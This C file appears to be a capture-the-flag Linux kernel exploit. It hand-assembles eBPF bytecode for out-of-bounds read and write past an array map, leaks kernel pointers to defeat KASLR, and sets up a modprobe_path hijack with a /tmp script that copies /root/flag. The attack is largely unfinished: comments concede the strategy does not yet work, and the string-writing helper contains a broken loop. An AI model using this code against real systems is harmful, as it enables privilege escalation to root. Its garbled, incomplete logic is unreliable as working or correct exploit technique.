#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

void write_str(int64_t off, const char *s) {
    while (*s) {
        uint64_t v = 0;
        for (int i = 0; i < 8 && s[i]; i++) v |= ((uint64_t)(unsigned char)s[i]) << (i * 8);
        arb_write(off, v);
        off += 8;
        while (*s && (s - s) % 8 != 0) s++;
        for (int i = 0; i < 8 && *s; i++, s++);
    }
}

int main() {
    printf("=== eBPF Privilege Escalation ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] Map fd: %d\n", mfd);

    /* Find kernel text pointer */
    uint64_t ktext = 0;
    for (int64_t off = 0; off < 0x300; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 40) == 0xffffff) {  /* 0xffffffff... pattern */
            ktext = v;
            printf("[+] Kernel text ptr at +0x%lx: 0x%lx\n", off, v);
            break;
        }
    }

    if (ktext == 0) {
        printf("[-] No kernel text pointer found\n");
        return 1;
    }

    /* Calculate kernel base (aligned to 2MB for KASLR) */
    uint64_t kbase = ktext & ~0x1fffffULL;

    /* Try common kernel bases */
    printf("[*] Estimated kernel base: 0x%lx\n", kbase);

    /* modprobe_path offset varies by kernel version */
    /* For kernel 6.12.x, typical offset is around 0x1c78d40 */
    /* Let's try to find it by scanning for "/sbin/modprobe" */

    uint64_t modprobe_off = 0x1c78d40;  /* Default guess */

    /* Alternative: directly look for the string in .data section */
    /* .data is typically around offset 0x1c00000 - 0x2000000 from base */

    printf("[*] Setting up modprobe trigger...\n");

    /* Create payload script */
    int fd = open("/tmp/x", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd >= 0) {
        const char *payload =
            "#!/bin/sh\n"
            "cp /root/flag /tmp/flag 2>/dev/null\n"
            "chmod 777 /tmp/flag 2>/dev/null\n"
            "cat /root/flag > /tmp/flag2 2>/dev/null\n"
            "chmod 777 /tmp/flag2 2>/dev/null\n";
        write(fd, payload, strlen(payload));
        close(fd);
        chmod("/tmp/x", 0755);
    }

    /* Create trigger binary (unknown format to trigger modprobe) */
    fd = open("/tmp/pwn", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd >= 0) {
        char trigger[] = "\xff\xff\xff\xff";  /* Unknown magic */
        write(fd, trigger, sizeof(trigger)-1);
        close(fd);
        chmod("/tmp/pwn", 0755);
    }

    /* Now we need to find and overwrite modprobe_path */
    /* The challenge is we have heap-relative OOB, not absolute addressing */

    /* Strategy: Find a heap pointer that points to modprobe_path or a known structure */
    /* Then calculate the offset */

    printf("[*] Scanning for useful pointers...\n");

    /* The bpf_map structure has pointers we can use */
    /* At offset ~0x1d0-0x200 we found kernel text pointers */
    /* These are likely bpf_array_ops pointers */

    /* array_map_ops is at a known offset from kernel base */
    /* Let's read more pointers to identify the structure */

    uint64_t ops_ptr = 0;
    for (int64_t off = 0x1d0; off < 0x210; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 40) == 0xffffff) {
            printf("    Ops ptr at +0x%lx: 0x%lx (offset from base: 0x%lx)\n",
                   off, v, v - kbase);
            if (ops_ptr == 0) ops_ptr = v;
        }
    }

    if (ops_ptr) {
        /* array_map_ops is at known offset in kernel */
        /* Use this to calculate actual kernel base */
        /* array_map_ops offset in 6.12.x is typically around 0x17xxxxx or 0x18xxxxx */

        printf("[*] Trying to identify kernel base from ops pointer...\n");

        /* Try different base alignments */
        for (uint64_t base = (ops_ptr & 0xffffff00000000ULL) | 0xffffffff80000000ULL;
             base < ops_ptr; base += 0x200000) {
            uint64_t test_modprobe = base + modprobe_off;
            /* Check if reasonable */
            if (test_modprobe > 0xffffffff80000000ULL &&
                test_modprobe < 0xffffffffc0000000ULL) {
                printf("    Potential modprobe_path at 0x%lx\n", test_modprobe);
            }
        }
    }

    /* Since we have relative OOB only, we need a different strategy */
    /* Let's find a heap object that contains modprobe_path address */

    /* Or: use the write primitive to corrupt bpf_map_ops and gain code execution */

    printf("\n[*] Attempting direct flag read via larger heap scan...\n");

    /* Scan further in heap for interesting data */
    for (int64_t off = 0; off < 0x10000; off += 0x100) {
        uint64_t v = arb_read(off);

        /* Look for "/sbin" or "/root" strings */
        char *c = (char*)&v;
        if (c[0] == '/' && c[1] == 's' && c[2] == 'b') {
            printf("    Found /sb* at +0x%lx: 0x%lx \"%.8s\"\n", off, v, c);
        }
        if (c[0] == '/' && c[1] == 'r' && c[2] == 'o') {
            printf("    Found /ro* at +0x%lx: 0x%lx \"%.8s\"\n", off, v, c);
        }
    }

    printf("\n[*] Done scanning. Try: cat /tmp/flag /tmp/flag2\n");

    /* Try direct flag locations */
    system("cat /root/flag 2>/dev/null || echo 'Direct read failed'");
    system("cat /flag 2>/dev/null || echo 'No /flag'");
    system("ls -la /root/ 2>/dev/null || echo 'Cannot list /root'");

    close(mfd);
    return 0;
}
